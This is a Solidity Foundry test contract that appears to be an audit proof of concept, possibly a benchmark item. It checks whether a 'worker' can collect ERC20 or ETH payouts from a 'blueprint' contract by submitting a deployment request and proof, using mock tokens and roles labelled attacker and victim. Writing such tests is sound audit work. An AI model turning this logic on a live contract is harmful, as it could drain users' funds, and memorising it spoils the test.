// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_444_L07_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }

    function _createRequest(address user, bytes32 pid) private returns (bytes32) {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        address user = address(0xBEEF);
        bytes32 pid = keccak256("proj");
        bytes32 reqId = _createRequest(user, pid);

        address worker = address(0xCAFE);
        _attacker(worker);
        _victim(user);
        _protocol(address(blueprint));

        uint256 workerBalBefore = mockToken.balanceOf(worker);
        uint256 feeBalBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());
        uint256 workerEthBefore = worker.balance;

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);

        // try proof submission too
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof");

        uint256 workerBalAfter = mockToken.balanceOf(worker);
        uint256 feeBalAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());
        uint256 workerEthAfter = worker.balance;

        // Claim: worker acceptance/proof moves funds to worker. Assert it happened.
        assertGt(workerBalAfter, workerBalBefore, "no ERC20 payout to worker");
        assertGt(workerEthAfter, workerEthBefore, "no ETH payout to worker");
    }
}
